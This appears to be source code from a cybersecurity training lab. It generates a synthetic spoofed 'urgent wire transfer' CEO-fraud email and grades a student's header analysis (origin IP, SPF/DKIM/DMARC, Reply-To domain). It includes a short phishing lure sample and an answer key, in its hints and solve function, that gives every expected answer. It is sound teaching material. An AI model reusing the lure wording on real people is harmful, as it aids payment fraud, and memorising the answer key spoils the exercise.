    const origin = `${rng.pick(['185.234.219', '91.92.240', '45.88.97'])}.${rng.int(2, 250)}`;
    const spf = rng.pick(['fail', 'softfail']);
    const dkim = rng.pick(['none', 'fail']);
    const ceo = rng.pick(['Maria Lopez', 'David Chen', 'Sarah Kim']);
    const hops = [`Received: from mx.${corp} (mx.${corp} [10.0.0.25])\n\tby mail.${corp} with ESMTPS; Wed, 18 Nov 2026 09:14:09 +0000`, `Received: from relay.bulkmail.test (relay.bulkmail.test [${rng.pick(['104.47', '52.100'])}.${rng.int(1, 250)}.${rng.int(1, 250)}])\n\tby mx.${corp} with ESMTP; Wed, 18 Nov 2026 09:14:07 +0000`, `Received: from mail.${look} (unknown [${origin}])\n\tby relay.bulkmail.test with SMTP; Wed, 18 Nov 2026 09:14:03 +0000`];
    const text = `${hops.join('\n')}\nAuthentication-Results: mx.${corp};\n\tspf=${spf} (sender IP is ${origin}) smtp.mailfrom=${look};\n\tdkim=${dkim} header.d=${look};\n\tdmarc=fail action=quarantine header.from=${corp}\nReturn-Path: <bounce@${look}>\nFrom: "${ceo}" <${ceo.split(' ')[0].toLowerCase()}@${corp}>\nReply-To: <${ceo.split(' ')[0].toLowerCase()}.office@${look}>\nTo: finance@${corp}\nSubject: Urgent wire transfer – confidential\nDate: Wed, 18 Nov 2026 09:14:01 +0000\nMessage-ID: <${rng.int(1e6, 9e6)}@${look}>\n\nI need you to process a wire transfer today. I am in meetings – reply by email only.\n`;
    fileAt(soc.ws.sys!, '/home/student/mail/suspect.eml', text, 0o644, 'student', 'student');
    soc.finalize();
    const tasks: Task[] = [
      { id: 'file', text: 'Write ~/cases/headers.txt with lines origin_ip=, spf=, dkim=, dmarc=, reply_to_domain=, verdict= (spoofed or legitimate).', explain: 'key=value lines.', check: ({ topo }) => {
          const k = kv(fileText(topo, 'ws', '/home/student/cases/headers.txt'));
          const want: Record<string, string> = { origin_ip: origin, spf, dkim, dmarc: 'fail', reply_to_domain: look, verdict: 'spoofed' };
          for (const [key, v] of Object.entries(want)) if ((k[key] ?? '').toLowerCase() !== v) return failR(`${key} is "${k[key] ?? 'missing'}" – check the headers again.`);
          return pass('Header analysis correct.');
        } },
      { id: 'q1', text: 'Answer: which Received header is closest to the true origin?', explain: 'The bottom one.', check: ({ answers }) => pickAnswer(answers, 'q1', 'The lowest (last) Received header') },
      { id: 'q2', text: 'Answer: why did DMARC fail although the From address shows your own domain?', explain: 'Alignment.', check: ({ answers }) => pickAnswer(answers, 'q2', 'Neither SPF nor DKIM passed for a domain aligned with the From domain') },
      ...(hard(mode) ? [{ id: 'q3', text: 'Answer: the type of attack.', explain: 'Executive impersonation for payment.', check: ({ answers }: { answers: Record<string, string> }) => pickAnswer(answers, 'q3', 'Business email compromise (CEO fraud)') }] : []),
    ];
    const lines = [`origin_ip=${origin}`, `spf=${spf}`, `dkim=${dkim}`, 'dmarc=fail', `reply_to_domain=${look}`, 'verdict=spoofed'];
    const cmds = [`printf '%s\\n' ${lines.map(sq).join(' ')} > ~/cases/headers.txt`];
    return {
      seed,
      brief: `Finance received an "urgent wire transfer" request that appears to come from the CEO, ${ceo}. The raw message is in ~/mail/suspect.eml. Analyse the headers: trace the true origin, interpret SPF/DKIM/DMARC and the reply path, and record your verdict in ~/cases/headers.txt.`,
      summary: `${origin} / ${look}`,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Origin header', options: ['The lowest (last) Received header', 'The top Received header', 'The From header', 'The Message-ID'] }, { id: 'q2', label: 'Why DMARC failed', options: ['Neither SPF nor DKIM passed for a domain aligned with the From domain', 'The message was too large', 'DMARC only checks the subject', 'The Reply-To was missing'] }, ...(hard(mode) ? [{ id: 'q3', label: 'Attack type', options: ['Business email compromise (CEO fraud)', 'Ransomware', 'Watering hole', 'Credential stuffing'] }] : [])],
      examMinutes: 20,
      guided: [
        { title: 'Headers', device: ANALYST, cmd: 'cat ~/mail/suspect.eml', body: 'Received lines, Authentication-Results, Return-Path, From, Reply-To.' },
        { title: 'Origin', device: ANALYST, cmd: "grep -A1 '^Received' ~/mail/suspect.eml", body: 'The last one is the first hop.' },
        { title: 'Record', device: ANALYST, cmd: 'nano ~/cases/headers.txt', body: 'key=value per line.' },
      ],
      hints: ['Bottom-up.', 'grep -i authentication -A3', 'smtp.mailfrom vs header.from.', 'Reply-To domain is where answers would go.', lines.join('\n')],
      solution: lines.join('\n'),
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: 'The lowest (last) Received header', q2: 'Neither SPF nor DKIM passed for a domain aligned with the From domain', ...(hard(mode) ? { q3: 'Business email compromise (CEO fraud)' } : {}) }, events: [] };
      },
    };
  },
};
void dnsNoise;
